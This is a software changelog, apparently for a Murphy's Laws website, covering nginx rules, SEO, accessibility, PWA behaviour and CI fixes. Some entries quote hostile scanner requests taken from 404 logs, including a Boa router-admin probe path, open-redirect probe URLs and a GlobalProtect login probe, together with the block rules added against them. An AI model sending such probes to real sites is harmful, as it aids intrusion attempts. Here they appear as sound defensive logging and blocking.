- The daily report's suspicious user agents no longer list You.com's YouBot, Mindful Browser's MindfulBot, Inetdex's INETDEX-BOT or Bertina's BertinaBot (each names itself and gives an info page). This only hides them from the report; nothing is blocked. Left listed on purpose: `ModatScanner` (a scanner), `StyxSearchBot` (a bare IP as info URL), `LinkResearchBot` (no owner or info page; it probed link-building paths), and the browser-looking Chrome agents and the Safari 8 `(Gort)` agent. Backend bumped to `2.3.148`; root to `2.9.8`.
- The daily report's suspicious user agents no longer list Google's GoogleOther (requests from Google's own address range), LinkedIn's link-preview fetcher (LinkedInBot) or the Irish Web Discovery Engine (which names itself and gives an info page). This only hides them from the report; nothing is blocked. Left listed on purpose: the scanners (Taktikal, Modat, Palo Alto Cortex Xpanse), `quillbot.com` (a bare domain with no info page or documented crawler name), `TestUserAgent`, and browser-looking agents. Backend bumped to `2.3.146`; root to `2.9.2`.
- Review fixes for the language hub groups: the links of the About group now keep the 44 px minimum target size of `web/DESIGN.md` (`--component-control-min-size`), the hub test also asserts the rendered heading text of every group, `TODO.md` tracks the native readers' check of the two new headings (`hub.group_guides`, `hub.group_collections`), and a doc comment, a test title and a README line no longer misdescribe the code. Bump: root 2.8.9, web 3.6.6.
- Native CI starts only for what the iOS and Android builds read. CodeQL (Swift and java-kotlin) treated all of `shared/**` except `shared/docs` as an input of both builds, so a change such as `shared/modules/law-seo.ts` (web and backend only) started both native analyses. Its filter now lists what the builds read, the same list as `ios-ci.yml` and `android-ci.yml`: `ios/**` or `android/**`, `shared/DESIGN.md`, `shared/design-tokens/**`, `web/DESIGN.md`, `web/styles/partials/variables.css`, `shared/content/**` (both apps bundle it: `ios/project.yml` Content group, Gradle `copySharedContent`), `.github/actions/**`, `.nvmrc` and the workflow's own file. The root `package.json` and `package-lock.json` are read too but left out on purpose, since nearly every PR bumps the root version; pushes to main and the weekly CodeQL run catch a toolchain break. iOS CI and Android CI gain `shared/content/**`, `.github/actions/**` and `.nvmrc` and `.nvmrc`, and iOS CI gets a per-PR concurrency group that cancels in-progress runs on pull requests. Required check names are unchanged, a skipped job still satisfies them, and pushes to main and the weekly CodeQL run still analyse everything. `scripts/codeql-workflow.test.ts` maps sample changed-file lists to the expected outputs of all three workflows and keeps their lists identical. Bump: root 2.8.7.

### Fixed
- Daily 404 report of 22 December 2026: the Boa router-admin probe `POST /boaform/adminformLogout//boaform/admin/formTracert6` (one address, two requests, agent `Mozilla/5.0`) is answered with a 444 by the `$scanner_path` map in `nginx.conf`: the `.asp` variants of that sweep were already dropped by the extension rule, the extensionless form paths were not, so a root-anchored `/boaform` pattern now covers them (`/law/boaform`, `/boaformx` and `?q=boaform` still pass). `/law/1185`, `/law/1943`, `/law/2370` and `/law/2396` (removed laws, 2 requests each, Meta's crawler) are added to the removed-law item in `TODO.md`; `/law/1736`, `/law/1920`, `/law/2371` and `/law/2372` repeated. Left alone: `/pendo.js` (13 requests since the logs began, Google Cloud addresses, referred by our own `index-legacy` bundle or a copy of it on another domain: a renderer resolving the bundle's Pendo agent URL against our origin; the site serves no such file). Web bumped to `3.7.92`; root to `2.9.121`.
- The "Update Available" toast shows once per version. The first-seen date it keeps in localStorage (`pwa_update_first_seen`) is now a record of the build the page runs (`VITE_APP_VERSION`), that date and whether the toast showed for it (`web/src/utils/update-policy.ts`). Once the toast has shown for a build it does not show again for that build, whatever the visitor answered: a newer release found by the hourly update check in a tab open for a week, another report in the same tab, another tab, or another visit on the same build no longer brings it back. Refresh no longer forgets the date before it asks the service worker to switch, so a switch that does not happen does not restart the week. A page on another build starts over, and the record is still forgotten once no new version is waiting. A plain number left by the earlier format is ignored, so the week starts again once for those visitors. The toast is recorded as shown when it is on screen, not when it is requested (it can wait behind the consent bar or another notice first), and a timer that fires looks again at what another tab stored. The Later hold (`pwa_update_later`) still applies to a build whose toast has not shown yet. Bump: root 2.9.105, web 3.7.79.
- Pressing Refresh on the "Update Available" toast now reloads the page even when the update check fails. A failed update check (`registration.update()` in `web/src/utils/service-worker-registration.ts`) used to stop the switch with no reload and no message, after the toast had already closed and forgotten its first-seen date; the failure is now caught and passed to `onRegisterError` (a console log in `main.ts`), the waiting version is still told to take over, and the page reloads when none is waiting. If the waiting version has not taken over 3 seconds after Refresh, the page reloads anyway. `web/tests/service-worker-registration.test.ts` covers the failed check, the fallback reload and a call that asks for no reload. Bump: root 2.9.103, web 3.7.77.
- A tap on the thumb icon of a Law of the Day vote button on the home page now casts the vote. The widget's click handler returned early unless the clicked element was an `HTMLElement`, so a click on the icon (an SVG element) did nothing and sent no `law_voted` event; only a tap on the count or the button's padding worked. It now accepts any `Element`, as the law card voting handler (`web/src/utils/voting.ts`) already does, and `closest('button[data-vote]')` finds the button. `web/tests/law-of-day.test.ts` clicks the icon itself. Bump: root 2.9.104, web 3.7.78.
- A click on a law link in a home page law card (the Trending Now list) opens that law in the app. The home click handler sent it to the law route without the law's address and let the link's own page load run, so the click showed an empty law route and then reloaded the page. It now passes the link's `data-param` (or the card's `data-law-id`) and stops the page load, like the related laws on the law page; a modified or middle click still opens a new tab, and a link with no law to open keeps its page load. `web/tests/home-coverage.test.ts` covers each case. The click is reported as `home_law_opened` like the other home law opens. Bump: root 2.9.107, web 3.7.81.
- A file picked from the Download menu (PDF, CSV, Markdown or plain text) keeps its temporary download link for 40 seconds after the click instead of losing it at once. Some phone browsers start saving after the click returns and may cancel a download whose link is already gone. `downloadFile` in `web/src/utils/export.ts` now revokes the object URL on a timer, and `web/tests/export.test.ts` checks that it stays alive until the delay passes. Bump: root 2.9.108, web 3.7.82.
- `sanitize-db-copy.sh` now stops with its usual "sanitize-db-copy: ..." message when it cannot remove the leftover `-shm` file, instead of ending on `rm`'s own error (review of the previous entry). A test for a `-journal` file next to a copy that was in WAL mode was tried and dropped: SQLite deletes such a file itself when the copy leaves WAL mode, so that guard cannot be reached. Bump: root 2.9.89, backend 2.3.172.
- `backend/scripts/sanitize-db-copy.sh` no longer fails on SQLite 3.54, which leaves an empty `-shm` file next to a copy that has just left WAL mode (older versions delete it), so the script's no-sidecar check refused the copy and 26 tests in `backend/tests/scripts/sanitize-db-copy.test.ts` failed on a Mac with 3.54, blocking the pre-commit hook. The script now reads the journal mode first and removes the `-shm` only when the copy was in WAL mode and no `-wal` or `-journal` file is left; any other sidecar still stops it, and `verify` is unchanged. A new test covers the leftover `-shm`. Production runs SQLite 3.45.1 and was not affected. Bump: root 2.9.89, backend 2.3.172.
- A page the build no longer produces stops being served. The deploy uploaded `web/dist` into the staging copy (`~/deploy/murphys-laws`) with scp, which overwrites but never deletes, and `rsync -a --delete` from staging then copied stale pages back into the web root: the `web/dist/law/<slug>/` page of an unpublished law (still 200 with `index, follow` while the API said 404), and likewise a category, a translation the build withdraws (`shared/i18n/translations.ts`; the next edit to an English content page withdraws up to eight now that the stale allowlist is empty) or a removed route. A new deploy step, "Clear stale prerendered pages from staging", empties staging's `web/dist` except `assets/` before the upload, so staging mirrors the build; hashed bundles stay because the retention step keeps old ones on purpose. `web/tests/deploy-staging-mirror.test.ts` parses the workflow and pins the step, its order and what it deletes. Stale pages already in the web root go at the next deploy. The 404 or 410 decision for a removed law stays open. Bump: root 2.9.88, backend 2.3.171, web 3.7.63.
- The law page the backend writes for a law added after the last static build no longer runs wider than a phone's screen. Its `<main>` carried `class="flex-1 container page"` around the law's own `container page law-detail` wrapper, so the page was a container inside a container: in the flex column the outer one shrank to its content, and at 375 px the breadcrumb and card were 604 px wide and clipped on the right (card 343 px on the prerendered page), with the side padding doubled; at 1280 px the card was 1120 px against 1152 px. `backend/src/services/html-injection.service.ts` now writes `<main id="main-content" class="flex-1">`, as the static build does (`web/scripts/ssg.ts`) and as the app's own shell does, and a test pins it. Checked in the browser at 375 and 1280 px, light and dark: breadcrumb, card, heading and quote now have the same size and position as the prerendered page. The category pages keep their wrapper, because the static category pages write the same one. The category page's `<main>` class is now pinned by a test, and the end-to-end fake law page in `web/e2e/qa-regressions.spec.ts` uses the single-container `<main>` too. Bump: root 2.9.79, backend 2.3.170, web 3.7.59.
- Leaving a page no longer logs "WebMCP tool ... was not registered" in the console. Chrome rejects with an `AbortError` a registration that the site removes before the browser has settled it (navigating away, or a newer registration of the same name), and `registerWebMcpTool` now stays quiet when its own signal was already aborted and the error is that `AbortError`. Any other error still warns, including a refusal that arrives after the site removed the tool. Bump: root 2.9.77, web 3.7.58.
- The law page's breadcrumb (the static build and the backend's injected page) now writes the category crumb only when the law has both a category slug and a category name, as the app does. A law with a slug but no name got an extra "Murphy's Laws" crumb that the app drops when it takes over, so the breadcrumb lost an item and the page layout shifted. Tests cover the build's BreadcrumbList positions and the page without a category. Bump: root 2.9.76, web 3.7.57.
- The daily 404 report no longer lists the open-redirect probes `/r?url=http://testdomain.com` and `/redirect-to?url=http://testdomain.com` (2 requests each on 2026-12-19, from one address that has asked since 5 December and also tried `/redirect.php` and `/out.php`, which were already dropped): `nginx.conf` drops `/r` and `/redirect-to` at the root, and the scanner-defense test covers them and the real paths that must still pass. Left alone on purpose: `/law/2160`, `/law/255`, `/law/1917`, `/law/848` and `/law/929` (ids with no published law, so 404 is correct), `/sellers.json` (an ad-network crawler's guess; `ads.txt` is the file we publish) and the two `/assets/*.js.map` files (source maps are not shipped). Root bumped to `2.9.74`; web to `3.7.55`.
- The footer's Books and Posters links use the `footer.books` and `footer.posters` strings (new in `chrome.en.json`, with a `data-i18n` attribute), with one-word drafts in the eight locales (Bücher/Poster, Libros/Pósteres, Livres/Affiches, Buku/Poster, 書籍/ポスター, Livros/Pôsteres, Книги/Постеры, 书籍/海报), written without a translation service or a native reader, so the next chrome batch replaces them and a native reader should check them. nginx now serves `/manifest.webmanifest` as `application/manifest+json` (it went out as `application/octet-stream`, so a browser downloaded it and gzip skipped it) from a `location = /manifest.webmanifest` with its own `types` map and `Cache-Control: no-cache`, instead of the `default_type` fallback in the shared robots.txt and sitemap location. The prerendered pages (`location /`, and the `/law/<slug>` and `/category/<slug>` locations, whose late-law fallbacks keep the backend's own `max-age=60`) and every unhashed file with no rule of its own send `Cache-Control: no-cache`, so a deploy shows on the next visit: `ads.txt`, `llms.txt`, `llms-full.txt`, `social/home.webp`, the 73 poster previews under `/posters/preview/` (they were kept by the browser's own heuristic before and now cost a conditional request that nginx answers with a 304 and no body), and any unhashed font or source map. Revalidating the webp files instead of caching them for a year is a judgment call. The daily-email confirm and unsubscribe pages no longer give their brand link an `aria-label` that differs from its visible text ("Murphy's Law" and the tagline), which axe's `label-content-name-mismatch` flags; the link is named by its content, as the web header's is. `nginx.conf` is not mirrored in `backend/config/nginx-murphys-laws-enhanced.conf`, which only proxies to the development server. Bump: root 2.9.70, backend 2.3.166, web 3.7.54.
- The Android app shares a law's slug address (`https://murphys-laws.com/law/greys-law`) instead of its numeric id, which the site only redirects. `LawDto` and `Law` carry the API's `slug` (nullable, default null, so cached or offline laws and older payloads still work), the repository maps it, and one `lawShareUrl` function (`util/LawShareUrl.kt`) builds the link for the home and law detail screens, falling back to `/law/<id>` when a law has no slug or an empty or blank one (a unit test covers each). The iOS app is unchanged. Bump: root 2.9.72, Android 1.2.21 (28).
- The poster outlining tests no longer time out on a slow CI runner: `web/tests/outline-poster-svgs.test.ts` renders full-size posters and two of its tests took just over vitest's 5 s default under coverage (Web CI failed on `main` after the Noto Emoji merge), so the file now allows 60 s per test. Bump: root 2.9.65, web 3.7.49.
- Daily 404 report of 16 December 2026: `/category` (6 requests in two days, from Tencent addresses with an iPhone agent and SpiderLing; the parent of every `/category/<slug>` URL) is redirected to `/categories`, as `/law` is to `/browse`. `/law/329`, `/law/2001` and `/law/2171` (removed laws, mostly Meta's crawler, plus PetalBot, ElevenLabs, Baidu, Bytespider and MJ12bot) are added to the removed-law item in `TODO.md`; `/law/2144`, `/law/2371`, `/law/238`, `/law/1736` and `/law/1919` were already there and repeated. Left alone: `/app-ads.txt` (ads.txt checkers: Boldwin, chainofsale, BuiltWith, supplydb; the site publishes `ads.txt` only). Web bumped to `3.7.45`; root to `2.9.60`.
- Laws whose text holds a time were cut at its colon: `scripts/build-sqlite.ts` took the first colon of a law for the "Title: body" separator, so "...can be totaled correctly after 4:30 p.m. on Friday." was stored with the title "...after 4" and the text "30 p.m. on Friday." (the Law of the Day email of 2026-12-15 showed exactly that), and the two office laws "...leave by 7:00..." and "...starting your car at 11:00 pm..." the same way. The importer now splits through `splitTitleAndBody`, which ignores a colon with a digit on both sides (the three are the only lines of the archive whose split changes), and migration `033_fix_time_colon_law_title.sql` clears the title and restores the full sentence of each, matching the exact cut title and text so it is safe to run twice. Slugs are unchanged in existing databases. Backend bumped to `2.3.163`; root to `2.9.61`.
- Daily 404 report of 14 December 2026: the Palo Alto GlobalProtect login probe `/globalprotect/login.esp` (two addresses, Firefox 134 agent) is answered with a 444 by the `$scanner_path` map in `nginx.conf`: the existing rule only knew the hyphenated `/global-protect`, so it is now `global-?protect`, still root-anchored with a segment boundary (`/globalprotect-tips`, `/law/globalprotect` and `?q=globalprotect` pass). `/law/255`, `/law/1736`, `/law/1919` and `/law/1920` (removed laws, mostly Meta's crawler) are added to the removed-law item in `TODO.md`. Left alone: `/app-ads.txt` (ad-supply-chain crawlers; the site publishes `ads.txt` only), and `/mcp`, `/api/mcp` and `/sse` (Infrawatch and MCP-census probes; the MCP server is stdio-only). Web bumped to `3.7.44`; root to `2.9.57`.
- Daily 404 report of 12 December 2026: no code change. `/law/249`, `/law/929`, `/law/2160`, `/law/2227`, `/law/2371` and `/law/2372` (removed laws, 200 until 2026-11-30 or 2026-12-03 and 404 since, mostly Meta's crawler) are added to the removed-law item in `TODO.md`. Left alone: the `/.well-known/agent-card.json` probes (`Ziwei-Seat/1.0`), `/app-ads.txt` and `/sellers.json` (ad-supply-chain crawlers). No version bump (documentation only).
- `/index.html` now answers a 301 to `/` instead of a 200 page whose canonical points at `/`. Search Console listed it under "Duplicate, Google chose different canonical than user" (last crawled 2026-12-04). The rule in `nginx.conf` is a server-level `if` on `$request_uri`, not a `location = /index.html`, because `index index.html;` makes nginx request `/index.html` again internally for every request for `/`, and an exact location would send `/` into a redirect loop; `$request_uri` keeps the address the client asked for. A test pins the pattern, its matches and non-matches, and the absence of the exact location. The service worker no longer precaches `/index.html` or uses it as the offline navigation fallback (it uses `/`, which holds the same page): a precached copy would now be a redirected response, which the browser refuses for a navigation request, so an offline visitor would have got a network error instead of the app shell. Bump: root 2.9.34, web 3.7.26.
- `/products.json` (a Shopify catalog scrape: `/products.json?limit=250&fields=title,handle,product_type,tags,images,vendor&page=1`, seven 404s from five addresses since 2026-11-26) is answered with a 444 by the `$scanner_path` map in `nginx.conf`, instead of a 404 in the daily report. The pattern is root-anchored and ends at the query string, so `/law/products.json` and `?q=products.json` still pass. Left alone: `/law/82`, `/law/238` and `/law/2144` (law 238 is a rejected submission with no text, and 82 and 2144 are no longer in the database, nor in the 2026-11-25 backup; the pages answered 200 until 2026-12-03 only because stale prerendered copies were still served; there is nothing to redirect to, so the 404 stands; tracked in `TODO.md`). The six banners of the retired `/murphy/links.html` (`thesumlogo.gif`, `murphyandynamics.gif`, `ebauminsane.gif`, `HumorColumnistCom.gif`, `INVIS-A-WHEEL.gif`, `cheeringcharms.jpg`; about 34 addresses asked for each, none was ever in the repo) are served again from `web/public/img/`, so a crawler that follows the page's redirect no longer gets 404s. Web bumped to `3.7.25`; root to `2.9.33`.
- 22 `law_categories` rows that pointed at deleted laws are removed, and a law merge no longer leaves such rows behind (issue 525). `law_categories.law_id` is `ON DELETE CASCADE`, but `review-laws.ts` (`mergeLaws`) deleted the merged-away law through the `sqlite3` CLI, whose connections by default start with foreign keys off, so its category link stayed. Migration 032 deletes every `law_categories` row whose law is missing (on production `PRAGMA foreign_key_check` listed exactly those 22, and no orphan in `attributions`, `law_relations`, `votes`, `law_of_the_day_history` or `law_annotations`). `mergeLaws` now runs its delete through `DELETE_MERGED_LAW_SQL` (`backend/scripts/merge-laws-sql.ts`), which sets `PRAGMA foreign_keys = ON` in the same CLI call, so the delete cascades to all six child tables; the merged-away law's own category links are dropped, and the kept law keeps its categories. No visible change: category listings join through `laws`. Tests run the real `sqlite3` CLI to show the plain delete leaves orphans and the new one does not. Bump: root 2.9.31, backend 2.3.154.
- The Law Not Found state of `/law/<id>` no longer offers Try Again. It only repeated the request the API had just answered with a 404, so its first action could not help a visitor. Browse All Laws is now the first, filled action and Go Home the outline one (`web/src/views/law-not-found-extras.ts`). The load-failure state (`We couldn't load this law`) keeps its Try Again. After a retry from the load-failure state ends in a 404, focus moves to the first action of the state on screen, Browse All Laws, instead of the Try Again button that is no longer there (`web/src/views/law-detail.ts`). Bump: root 2.9.27, web 3.7.22.
- The prerendered law card has a save button. When a law page's request fails, the page keeps the law card that came with it, and that card had the vote buttons but no way to save the law. The static build now writes the same `data-favorite-btn` button the app's card has (disabled until the app runs, with the law's id, text and title), and the law view enables it, marks a law this browser already saved, and hides it when favorites are turned off. Bump: root 2.9.26, web 3.7.21.
- The Chinese and Japanese pages showed literal `**` instead of bold text (for example the labels in the bullet lists of `/zh/origin-story`, `/zh/about` and `/zh/privacy`). A closing `**` that follows punctuation such as `：` or `。` and is followed directly by a character does not close the bold in Markdown, and these languages have no space there. The punctuation now sits outside the bold (`**Label**：text`), in 69 places across nine Chinese pages and, for a quoted phrase, one Chinese and one Japanese page. A new test renders every translated page and fails on a literal `**`. The translated origin story pages also lacked the rocket-sled photo, because only the English page added it; they now show it, with the alt text and caption in the page's language (`web/scripts/content-figure-text.ts`, a language without an entry shows the English text). The initial bundle is 481222 bytes. Bump: root 2.9.20, web 3.7.16.
- The literal bold marker test (`web/tests/translated-markdown-bold.test.ts`) reads the rendered page through the DOM instead of removing tags with regular expressions, which CodeQL flagged as incomplete multi-character sanitization. Bump: root 2.9.21, web 3.7.17.
- Two links that sent Google to a 404 or a redirect (Search Console, Page indexing, 2026-12-07). `llms.txt` named the embed card as `https://murphys-laws.com/embed/law/:id`, a route pattern that Search Console reported as a 404; it now says `/embed/law/<law id or slug>`, and its oEmbed example uses a slug address. The oEmbed discovery `<link>` on every law page (`oembedDiscoveryLink`, now taking the law and using `lawPath`) named the law by its id, which redirects, and now names it by its slug (an id only for a law with no slug yet); the oEmbed endpoint already accepts either. A test keeps full-URL route placeholders and numeric `/law/<id>` links out of `llms.txt` (relative paths are allowed). The other not-indexed reports look expected: old `/law/<id>` addresses that redirect, ids of removed laws that answer 404, and `?ref=` or `?sort=` variants that Search Console lists as alternates of their canonical page. Bump: root 2.9.24, backend 2.3.151, web 3.7.19.
- The Root checks Scripts tests failed on main after the daily-email confirmation change (PR #509) edited `shared/content/privacy.md`: the eight translated privacy pages were stale and not allowlisted. They are now allowlisted in `shared/content-i18n/stale-allowlist.json` (dated 2026-12-06, so the 30-day grace ends 2027-01-05) and the translation is tracked in `TODO.md`. The same merges (#508, #509, #510) also pushed the initial JavaScript past its budget (483969 bytes against 481280), so Web CI failed on main too. The Law Not Found state (its markup, the search box and the suggested laws) is now its own chunk, `law-not-found-extras`, loaded when that state first shows: the initial bundle is 481196 bytes again and the budget is unchanged. If the chunk cannot load (a tab left open across a deploy, or no connection) the load failure state, which has the same Try Again button, is shown instead (the failure is logged and sent to Sentry, whether the chunk could not load or the state could not be drawn), and the suggested laws that failed to load are logged and asked for again on Try Again, and the loading message stays up until the chunk is ready. Bump: root 2.9.19, web 3.7.15.
- The scripts test that compares `scripts/i18n/page-meta.ts` with `CONTENT_PAGES` in `web/scripts/ssg.ts` accepts the optional `headTitle` the project-management entry now has; it read that line as part of the title and failed the Scripts tests check of the Bing title fix. Bump: root 2.9.6.
- Bing Site Scan warning "Title too long" on `/murphys-law-project-management`: the `<title>` was "Project Management vs. The Universe: A Survival Guide - Murphy's Law Archive" (76 characters, over Bing's 70). It is now "Murphy's Law in Project Management - Murphy's Law Archive" (57), in the prerender (`headTitle` on the page's `CONTENT_PAGES` entry, used by `contentPageHeadTitle`) and in the client view's `document.title`. The H1, the Article headline and the breadcrumb keep the full title. Bump: root 2.9.5, web 3.7.4.
- Dependabot alert #27 (glob, medium, development scope): the build and lint tooling no longer pulls in glob 13, which is vulnerable up to 14.0.5. `@sentry/vite-plugin` moves from ^5.4.0 to ^11.23.0, whose bundler plugins depend on glob ^14.0.6, and an `overrides` entry gives `html-validate` glob ^14.0.6, because html-validate 11 (the first release without glob) needs Node 22.22 or newer while `.nvmrc` pins 22.20.0. The lockfile resolves glob to 14.0.7 (Node `18 || 20 || >=22`). Bump: root 2.9.4, web 3.7.3.
- One notice at a time, and fewer, calmer update toasts. The consent bar, the install prompt, the "Update Available" toast and the language suggestion no longer share the screen (priority in that order; `web/src/utils/notices.ts`): the install prompt no longer opens behind the consent bar, the update toast waits for the notice in front of it and 5 seconds of quiet, and the "Privacy choices" dialog takes the screen from the others. The update toast now shows only when the tab has been open for a week or the new version has been waiting for a week (a new version is otherwise picked up on the next visit), and the "Ready for Offline" toast is gone. The update toast had only a light design and showed as a white card with near-white text on the dark theme; it now uses the theme tokens that flip in dark mode, with the icon and focus ring in the dark link colour, high contrast and forced colors rules, a polite status region for its text only, and a fit for a 320px screen. Bump: root 2.9.0, web 3.7.0.
- The header language menu's tooltip no longer lingers over the open panel, and the end-to-end test that checks it (`the tooltip does not cover the open panel` in `web/e2e/locale-menu.spec.ts`) no longer fails now and then in CI (it failed on main and on PRs #480, #483 and #485 and passed on rerun). Root cause, a product bug and not a test race: the shared tooltip (`[data-tooltip]` in `components.css`) fades in and out over 150 ms, and the menu's rule that hides it while the panel is open only set `visibility: hidden` and `opacity: 0`, so opening the menu started a fade-out instead of removing the tooltip, and it stayed over the panel's first row for up to 150 ms. The test reads the computed style right after Enter, so it passed only when the keypress landed in the same frame as the focus that began the fade-in (a fast local machine) and failed when a frame had passed (a slow CI runner). `.locale-toggle[aria-expanded="true"]::before/::after` now has `transition: none`, so the tooltip goes at once. The test is deterministic and stricter: it waits for the tooltip to be fully shown before pressing Enter and confirms the menu is open before reading the style. Proof: without the CSS change the test fails on every run, with it it passes on every run, and the whole spec passes 150 of 150 runs on 4 workers. Bump: root 2.8.6, web 3.6.4.
- `/law/<id>` no longer waits for the app to show its largest element on a slow phone (issue #453, item 5; mobile Lighthouse reported a Largest Contentful Paint of 3.7 s to 4.6 s against 1.7 s to 2.0 s on the other pages). The prerendered law card was a plain block of small text inside a page laid out differently from the app's, and when the app's API request returned it replaced the card with its own, whose quote is large and bold, so the largest element was painted only after the bundle had downloaded and run. Chrome reports a later paint as the new LCP when it is larger than the earlier one, so the prerender now matches the app's layout: `buildStaticLawDetailContent` (`web/scripts/ssg.ts`) writes the card with the app's classes and structure (`section-card`, `card-header section-header`, `card-title section-title`, `card-body section-body`, a `lod-quote-large` quote, a `lod-attrib` attribution, the first word of the title accented, and the card footer with the vote counts and the Random law and Browse All Laws buttons in place of the old category and votes lines; the vote and Random law buttons are written `disabled`, since nothing answers them before the app runs, and `LawDetail` enables them when it takes over the card), the app's breadcrumb markup (`breadcrumb-list`, `breadcrumb-item`), the app's `law-context-inner` paragraph with the app's own fallback text (`getDefaultLawContext`) when a category has none, and the source status in its own "Source status" section after the editorial note, as in the app; the law page's `<main>` is `flex-1` like the app's, not `flex-1 container page`, which had narrowed the prerendered page by a container's padding on each side. `LawDetail` keeps the prerendered quote element in the card it renders when the loaded law has the same text instead of painting an identical copy. Laws added after the last build are still served by the backend's injected page (`html-injection.service.ts`), which keeps the old markup (TODO.md). With Lighthouse's applied throttling the largest element is now painted with the first paint (1.5 s, was 2.6 s on a local production build). Tests: `web/tests/law-prerender-parity.test.ts` reads the app's card and breadcrumb templates and fails when the prerendered markup drifts from them; `web/tests/law-detail.test.ts` builds its prerendered page with `buildStaticLawDetailContent` and covers the kept quote, a retry that finds the law, and the replaced quote; `web/e2e/prerender-law-page.spec.ts` observes the browser's LCP entries on the production build (it reads the prerendered title by removing the known accent span, not with a tag-stripping pattern, which CodeQL flags; it opens the law by its slug and answers the API with the prerendered law's id, category and context text, so the app renders what the build wrote). Bump: root 2.8.5, web 3.6.3.
- Law page titles fit what a phone shows, and a cut never ends in a dangling mark (issue #453, item 3; the description half shipped in 2.6.348). A law page's `<title>` (also `og:title` and `twitter:title`) is now at most 55 characters, down from 60: the law's name plus " - Murphy's Law Archive" when both fit (571 of the 2,505 published laws), otherwise the law's name alone, because the site name would leave about 30 characters for the law and the search engine already shows the site name from the home page's WebSite data. Before, 1,359 titles were 56 to 60 characters, and a long law was cut with `truncateTitle`, which left the comma in titles like "If your advance is going well,... - Murphy's Law Archive". A new `cutForSnippet` in `shared/modules/law-seo.ts` (shared by the prerender, the app's router and the backend's pages for laws published after the build) shortens a title or a description to the last whole sentence that keeps most of the room (a title needs the sentence to fill two fifths of the room, a description three fifths; a sentence-ended title carries no full stop, and a word-cut one ends in "..." unless an id follows), otherwise to the last word that fits; the cut steps back past punctuation, words that need the next one ("walking into", "at least", "the") and an open parenthesis or double quote before adding "...", and never splits a surrogate pair. Descriptions that end in an ellipsis fall from 284 to 244 of 2,505 (and from 433 to 249 of the 2,465 laws the database builds from the markdown archive); id-tagged titles from 68 to 35 of 2,505 (98 to 65 of 2,465) because titles now keep more of each law and so collide less. Every title and description stays unique, and the schema headline and structured data are unchanged. A new backend test, `backend/tests/law-seo-dataset.test.ts`, pins the limits (title at most 55, description at most 120, all unique, no cut ending in punctuation or an open bracket or quote) over every published law of the database `npm run build:db` makes, and fails in CI if that database is missing. `cutAtWord` (push notifications, corollary cards) and `truncateTitle` (category titles) are unchanged. Not changed: when a visitor reaches a law page by in-app navigation the app writes the head without the "#id" made for laws that share their text, as before; those laws are served the prerendered head on a direct visit. Measure with a Search Console export by device 28 days after the deploy. Bumps: root 2.8.10, web 3.6.7, backend 2.3.145.
- Accessibility on a phone (issue #453, item 6): the colour contrast of the offline-ready toast, Lighthouse's `label-content-name-mismatch` (WCAG 2.5.3, Label in Name) and the language hubs' target size (WCAG 2.5.8, checked after the hub redesign). Measured against a production build and the live site at 375px with Lighthouse 12.8.2 and axe 4.12 (WCAG 2.2 AA tags plus the label rule), light and dark. On the English pages the content passes `color-contrast` and, since the footer links were made 44px in the previous change, `target-size`. The contrast failure the audit meets is the "Ready for Offline" toast, which appears on the first visit while the audit reads the page: its entrance faded in from opacity 0 and axe measures text at its current opacity (the title read 1.17:1 in dark mode, 3.2:1 in light), and in dark mode the toast kept `--surface`, which stays white, under the light `--fg` (1.2:1 once fully shown). The entrance now only slides (`pwa-slide-up` has no opacity), and `theme.css` gives `.pwa-notification` and its secondary button's hover the page-following surface of the content card in both dark selectors. Label in name: the vote buttons (home, Law of the Day, `/examples`, `/browse`, `/categories`, law pages, corollaries) had an `aria-label` ("Upvote this law") that replaced their visible count in the accessible name; the label is now visually hidden text before the count (`.visually-hidden`), so the name is "Upvote this law 12", screen reader users hear the count, and the live count updates need no code. The category cards' `aria-label` ("Murphy's War Laws - 213 laws") left out the description, so it is gone and the name is the card's own text. The Law of the Day link (in `index.html`'s early script too), the "Submit Law" and both "View Full Calculator" buttons, and the header brand link had labels that did not contain their visible text: the link, the Submit Law button and the brand link have no `aria-label` now (the name is their visible text), the calculator buttons' labels start with the visible words ("View Full Calculator, Sod's Law"), and the `brand.home_label` string is removed from `chrome.en.json` and the eight locales (the catalog test fails on an unused key). Target size: the language hubs' article list was a bare `ul` of 18px links; the hub redesign on main (cards) replaced it, and the axe run covers the eight hubs. The brand link is 44px tall (`min-height: var(--component-control-min-size)`; the header row was already taller). `web/e2e/accessibility.spec.ts` now runs 11 routes at 375px and at desktop width, light and dark, with the WCAG 2.2 AA tags and the label rule, fails on any violation of any impact, and audits the toast while it slides in. The daily email section's browser-notification button was hidden with the `.hidden` class, which `.btn` overrides (it sets `display` later in the cascade), so where web push is not supported or before the subscription check answered it showed as an empty 44px button with no accessible name (axe `button-name`); it uses the `hidden` attribute now. Still under the 44px goal, all above 24px or spaced: breadcrumb links, law-card category chips and "read" links, the Law of the Day distribution links and inline links in text (tracked in `TODO.md`). Bumps: root 2.8.11, web 3.6.8.
- The meta description of the `/examples` page in es, id, pt, fr, de and ru is shortened to 106-118 characters (issue #453, item 4), so a phone result no longer cuts it (the English one was done in #467; zh and ja were already short). Each keeps the page's own wording of the law ("todo lo que puede salir mal, saldrá mal", "tout ce qui peut mal tourner finira par mal tourner", and so on) and the frame around it is shortened or reworded (the Russian one now uses the page body's wording of the law). These six were written in the session, not by the translation service or a native reader, and `reviewed_by` and `native_reviewed_by` are unchanged; a test (`web/tests/ssg.test.ts`) now fails when any locale's description passes 120 characters or loses its law. Bumps: root 2.9.0 to 2.9.1, web 3.7.0 to 3.7.1.
- A link inside a translated page stays in the reader's language (issue #451). The translated text keeps the English address of every link, so `/de/examples` sent a reader to the English `/examples/tech`. The build (`renderTranslatedPage`) now points an internal link, in the form `/examples/tech` or `https://murphys-laws.com/examples/tech`, at `/<code>/examples/tech` when that locale has the page, with the query string and fragment kept, through `localizeLinks` in `shared/i18n/localize-links.ts`. A link to a page the locale does not have, to the home page, to an app route (`/browse`, `/law/12`, `/category/...`) or to another site is unchanged and opens the English page, a bare address that is its own link text is left as it is so text and target agree, and an address inside a code block is never touched. An indexable translated page links only to indexable pages of its locale (`buildLinkTargets` in `web/scripts/locale-pages.ts`), so it never sends readers to a noindex page; a noindex page links to every built page of its locale. No locale changes status: all eight are still `draft`. Bump: root 2.7.1, web 3.5.1.
